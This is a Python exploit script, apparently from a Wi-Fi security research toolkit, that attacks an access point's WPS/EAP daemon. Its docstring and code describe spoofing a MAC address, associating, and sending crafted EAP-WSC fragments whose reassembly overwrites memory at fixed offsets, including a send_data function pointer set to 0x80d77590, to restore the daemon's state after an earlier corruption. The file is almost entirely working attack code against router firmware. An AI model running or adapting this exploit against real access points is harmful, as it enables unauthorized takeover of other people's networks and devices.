#!/usr/bin/env python3
"""Blind recovery when send_data points at the bare stub.

With send_data = frags+16 the daemon swallows every FRAG_ACK (our stub
returns without sending), so the normal reset cannot see FACKs. This walks
the state blind:

  1  one final fragment, deliberately wrong EAP id:
       copy runs at the current total_received, process_frag returns SUCCESS,
       ap_eap_sm_process_sta_msg zeroes total_received/total_bytes first, then
       the id mismatch deauths us and cleanUpSta frees the STA slot.
  2  re-associate: the next expanded frame creates a fresh STA (eap_id = 0).
  3  frag A (MF|LF 1398 zeros)  -> copy at frags+14
     frag B (MF 696 zeros,  total_bytes=0xFFFF at 0x27C,
                            send_data=0x80d77590 at 0x2B4)
     B's MF FACK now calls the restored real send_data -> a FRAG_ACK arrives,
     which is the success signal.
"""
from __future__ import annotations

import argparse
import asyncio
import logging
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from wifit3_wpsplinter import _u32, _wsc  # noqa: E402

from wifit3.campaigns.auth_assoc import Association, WlanTransport, build_client_leaving  # noqa: E402
from wifit3.campaigns.probe.broadcom_wps import next_event  # noqa: E402
from wifit3.device.manager import wlan_ifaces  # noqa: E402
from wifit3.dot11 import str_to_mac  # noqa: E402
from wifit3.dot11.wsc import messages as M  # noqa: E402
from wifit3.dot11.wsc.assoc_ie import WPS_REQ_REGISTRAR, wps_assoc_ie  # noqa: E402
from wifit3.models import AccessPoint  # noqa: E402

FRAG_MAX = 1398
FRAG_B_START = 14 + FRAG_MAX
SEND_DATA_OFF = 0x838
SEND_DATA_ORIG = 0x80d77590
FRAG_B_LEN = SEND_DATA_OFF + 4 - FRAG_B_START


def describe(ev) -> str:
    if ev is None:
        return "silence"
    if getattr(ev, "leave_frame", 0):
        return f"deauth/disassoc reason {ev.leave_reason}"
    if ev.eap is not None:
        return (f"eap id={ev.eap.eap_id} code={ev.eap.eap_code} "
                f"op=0x{ev.eap.wsc_opcode:02x} attrs={len(ev.eap.raw_wsc_attrs)}")
    return "event"


async def await_fack(transport, wait):
    deadline = time.monotonic() + wait
    while (rem := deadline - time.monotonic()) > 0:
        ev = await next_event(transport, min(0.5, rem))
        if ev is None:
            continue
        if ev.eap is not None and ev.eap.wsc_opcode == M.WSC_FRAG_ACK:
            return ev
    return None


async def run(args) -> int:
    ifaces = wlan_ifaces()
    if not ifaces:
        print("[-] no supported USB adapter")
        return 1
    iface = ifaces[0]
    try:
        if not await iface.connect():
            print("[-] adapter connect failed")
            return 1
    except Exception as exc:
        print(f"[-] adapter connect failed: {exc}")
        return 1

    ap = AccessPoint(bssid=args.bssid.lower(), ssid=args.ssid, channel=args.channel, wps=True)
    bssid = str_to_mac(ap.bssid)
    await iface.set_channel(ap.channel)
    fake = await iface.set_fake_mac(args.mac or None, bssid)
    if fake is None:
        print("[-] adapter cannot active-monitor")
        return 1
    our_mac = str_to_mac(fake)
    transport = WlanTransport(iface, bssid, our_mac)
    assoc = Association(iface, ap.bssid, ap.ssid or "", ap.channel, our_mac=our_mac,
                        assoc_trailer_ies=wps_assoc_ie(WPS_REQ_REGISTRAR, False),
                        auth_timeout=0.6, assoc_timeout=0.8)
    assoc.start()
    transport.start()

    async def send(payload: bytes) -> None:
        await transport.send_no_wait(M.build_data_frame(bssid, our_mac, bssid, payload))

    try:
        if not await assoc.associate(attempts=2):
            print(f"[-] assoc failed: {assoc.fail_reason}")
            return 1

        print("[*] step 1: final fragment, wrong id -> zero totals, free the slot")
        await send(_wsc(0xAA, b"\x00" * 12, mf=False))
        await asyncio.sleep(0.6)

        print("[*] step 2: re-associate")
        if not await assoc.associate(attempts=2):
            print(f"[-] reassoc failed: {assoc.fail_reason}")
            return 1

        print("[*] step 3: frag A + frag B restoring send_data")
        frag_b = bytearray(FRAG_B_LEN)
        frag_b[0x800 - FRAG_B_START:0x804 - FRAG_B_START] = _u32(0xFFFF)
        frag_b[SEND_DATA_OFF - FRAG_B_START:SEND_DATA_OFF - FRAG_B_START + 4] = _u32(SEND_DATA_ORIG)
        transport.drain()
        await send(_wsc(0x11, bytes(FRAG_MAX), declared=0xFFFF, mf=True))
        await asyncio.sleep(0.4)
        await send(_wsc(0x22, bytes(frag_b), mf=True))
        ev = await await_fack(transport, args.wait)
        print(f"[=] restore FACK: {describe(ev)}")
        if ev is None:
            print("[-] no FACK: send_data not restored (state was not where expected)")
            return 1
        print("[+] send_data restored; FACKs are live again")
        return 0
    finally:
        try:
            await iface.send_no_wait(build_client_leaving(bssid, our_mac))
        finally:
            transport.stop()
            assoc.stop()
            try:
                await iface.clear_fake_mac()
            except Exception:
                pass
            try:
                await iface.close()
            except Exception:
                pass


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("bssid")
    parser.add_argument("--ssid", default="")
    parser.add_argument("--channel", type=int, default=6)
    parser.add_argument("--mac", default="")
    parser.add_argument("--wait", type=float, default=5.0)
    args = parser.parse_args()
    logging.basicConfig(level=logging.INFO, format="%(levelname)s %(name)s: %(message)s")
    return asyncio.run(run(args))


if __name__ == "__main__":
    raise SystemExit(main())
